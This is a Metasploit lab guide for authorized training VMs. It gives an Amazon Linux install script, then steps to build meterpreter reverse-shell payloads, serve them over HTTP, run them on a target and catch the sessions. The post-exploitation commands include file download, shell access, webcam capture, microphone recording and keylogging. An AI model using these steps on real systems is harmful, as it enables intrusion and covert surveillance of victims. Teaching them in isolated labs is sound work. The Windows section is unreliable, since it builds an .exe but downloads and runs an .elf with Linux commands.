# Metasploit Framework — Installation + Basic Commands
### Amazon Linux (2023 / 2) Practical Training Guide
 
> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only**. Only run Metasploit modules against your own lab VMs. Do not scan or target any system you do not own or have explicit written permission to test.
 
---
 
# 1. Metasploit Installation (Amazon Linux)
 
```bash
#!/usr/bin/env bash
#
# setup_metasploit.sh
# Installs Metasploit Framework + dependencies on Amazon Linux (2023 / 2)
# Run as root: sudo bash setup_metasploit.sh
#
# Design notes:
# - Does NOT use 'set -e' globally, since some steps (service enable/start,
#   package name detection) are expected to fail on one path and succeed
#   on a fallback path. Critical steps check their own exit codes instead.
# - Uses --allowerasing on all yum installs to avoid conflicts like
#   gnupg2 vs gnupg2-minimal on Amazon Linux 2023.
# - Package lists are bash arrays (not backslash-continued lines) so the
#   script survives copy/paste between editors without breaking on stray
#   carriage returns.
 
set -uo pipefail
 
echo "=== [1/7] Updating system ==="
yum update -y --allowerasing
if [ $? -ne 0 ]; then
    echo "WARNING: yum update reported errors, continuing anyway..."
fi
 
echo "=== [2/7] Installing base dependencies ==="
yum groupinstall -y "Development Tools" --allowerasing
 
BASE_DEPS=(
    curl
    git
    wget
    tar
    libpcap-devel
    openssl-devel
    readline-devel
    zlib-devel
    sqlite-devel
    ncurses-devel
    which
)
 
yum install -y --allowerasing "${BASE_DEPS[@]}"
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to install base dependencies. Aborting."
    exit 1
fi
 
echo "=== [3/7] Installing PostgreSQL (Metasploit database) ==="
PG_PKG=""
if yum list postgresql15-server &>/dev/null; then
    PG_PKG="postgresql15"
elif yum list postgresql16-server &>/dev/null; then
    PG_PKG="postgresql16"
elif yum list postgresql-server &>/dev/null; then
    PG_PKG="postgresql"
else
    echo "ERROR: No postgresql-server package found in repos. Aborting."
    exit 1
fi
echo "Using PostgreSQL package: ${PG_PKG}"
 
yum install -y --allowerasing "${PG_PKG}" "${PG_PKG}-server" "${PG_PKG}-devel"
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to install PostgreSQL. Aborting."
    exit 1
fi
 
echo "=== [4/7] Initializing PostgreSQL database ==="
PG_DATA_EXISTS=0
if [ -d /var/lib/pgsql/data ]; then
    PG_DATA_EXISTS=1
else
    for d in /var/lib/pgsql/*/data; do
        if [ -d "$d" ]; then
            PG_DATA_EXISTS=1
            break
        fi
    done
fi
 
if [ "$PG_DATA_EXISTS" -eq 1 ]; then
    echo "PostgreSQL data directory already exists, skipping initdb."
else
    postgresql-setup --initdb 2>/dev/null \
        || /usr/pgsql-15/bin/postgresql-15-setup initdb 2>/dev/null \
        || /usr/pgsql-16/bin/postgresql-16-setup initdb 2>/dev/null \
        || echo "NOTE: initdb may have already been run, or ran under a different service name."
fi
 
systemctl enable postgresql 2>/dev/null \
    || systemctl enable postgresql-15 2>/dev/null \
    || systemctl enable postgresql-16 2>/dev/null \
    || echo "NOTE: could not enable postgresql service automatically."
 
systemctl start postgresql 2>/dev/null \
    || systemctl start postgresql-15 2>/dev/null \
    || systemctl start postgresql-16 2>/dev/null \
    || echo "NOTE: could not start postgresql service automatically."
 
echo "=== [5/7] Installing Metasploit Framework (official installer) ==="
curl -sSf https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb -o /tmp/msfinstall
if [ $? -ne 0 ]; then
    echo "ERROR: Failed to download msfinstall script. Check network/internet access."
    exit 1
fi
chmod 755 /tmp/msfinstall
/tmp/msfinstall
if [ $? -ne 0 ]; then
    echo "ERROR: Metasploit installer failed. Check output above for details."
    exit 1
fi
 
echo "=== [6/7] Initializing Metasploit database ==="
msfdb init
if [ $? -ne 0 ]; then
    echo "WARNING: msfdb init reported an issue. Run 'msfdb status' manually after this script finishes."
fi
 
echo "=== [7/7] Verifying installation ==="
if command -v msfconsole &>/dev/null; then
    msfconsole -v
    echo ""
    echo "=================================================="
    echo " SUCCESS: Metasploit installation complete."
    echo " Run 'msfconsole' to start, then 'db_status' to"
    echo " confirm the database connection is active."
    echo "=================================================="
else
    echo ""
    echo "=================================================="
    echo " ERROR: msfconsole not found after installation."
    echo " Check the output above for failures."
    echo "=================================================="
    exit 1
fi
```
 
**Purpose:**
- Update Amazon Linux and install build dependencies.
- Install and initialize PostgreSQL (Metasploit's database backend).
- Install Metasploit Framework via Rapid7's official installer.
- Initialize the Metasploit database and verify the install.
 
**Expected Output (end of script):**
```
==================================================
 SUCCESS: Metasploit installation complete.
 Run 'msfconsole' to start, then 'db_status' to
 confirm the database connection is active.
==================================================
```
 
---
 
# 1. Lap on Linux Machine
 
### 1. Start the Console
**Command**
```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp \
LHOST=<VM1-PRIVATE-IP> \
LPORT=1122 \
-f elf \
-o devil.elf
```
 
---
 
### 2. Start Temporary HTTP Server on VM1
**Command**
```
python3 -m http.server 8080

```
 
---
 
### 3. Download Payload on vm2 
**Command**
```
wget http://<VM1-PRIVATE-IP>:8080/devil.elf
chmod 777 devil.elf
```
---
 
### 4. Start Metasploit (VM1)
**Command**
```
sudo msfconsole

use exploit/multi/handler
set payload linux/x64/meterpreter_reverse_tcp
show options

set LHOST <VM1-PRIVATE-IP>
set LPORT 1122

show options
run
```

 
---
 
### 5. Run Payload on Target (VM2)
**Command**
```
./devil.elf
```
 
---
 
### 6. Meterpreter Session Enumeration
**Command**
```
sysinfo
getuid
ifconfig
ps
pwd
ls
```
 
---
 
### 7. File Transfer Practice
On VM2, create a harmless test file:
**Command**
```
echo "test file for lab" > /home/ec2-user/testfile.txt
```
**Then, in the Meterpreter session:**
```
download /home/ec2-user/testfile.txt
```
 
---
 
### 8. Linux Shell Practice
**Command**
```
shell
```
```
whoami
hostname
ifconfig
uname -a
exit
```
 
---
 
### 9. Session Exit
**Command**
```
exit
```


# 2. Lap on Windows Machine
 
### 1. Start the Console
**Command**
```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp \
LHOST=<LAB-ATTACKER-IP> \
LPORT=1122 \
-f exe \
-o devil.exe
```
 
---
 
### 2. Start Temporary HTTP Server on VM1
**Command**
```
python3 -m http.server 8080

```
 
---
 
### 3. Download Payload on vm2 
**Command**
```
wget http://<VM1-PRIVATE-IP>:8080/devil.elf
chmod 777 devil.elf
```
---
 
### 4. Start Metasploit (VM1)
**Command**
```
sudo msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_tcp
show options

set LHOST <VM1-PRIVATE-IP>
set LPORT 1122

show options
run
```

 
---
 
### 5. Run Payload on Target (VM2)
**Command**
```
./devil.elf
```
 
---
 
### 6. Meterpreter Session Enumeration
**Command**
```
sysinfo
getuid
ifconfig
ps
pwd
ls
```
 
---
 
### 7. File Transfer Practice
On VM2, create a harmless test file:
**Command**
```
echo "test file for lab" > testfile.txt
```
**Then, in the Meterpreter session:**
```
download testfile.txt
```
 
---
 
### 8. Windows Shell Practice
**Command**
```
shell
```
```
whoami
hostname
ifconfig
uname -a
exit
```
 
---

### 9. Privacy-Sensitive Meterpreter Capabilities

**Command**
```
webcam_snap
webcam_stream
record_mic 10
keyscan_start
keyscan_dump
keyscan_stop
```

 
### 10. Session Exit
**Command**
```
exit
```
### End of Lab Document
 
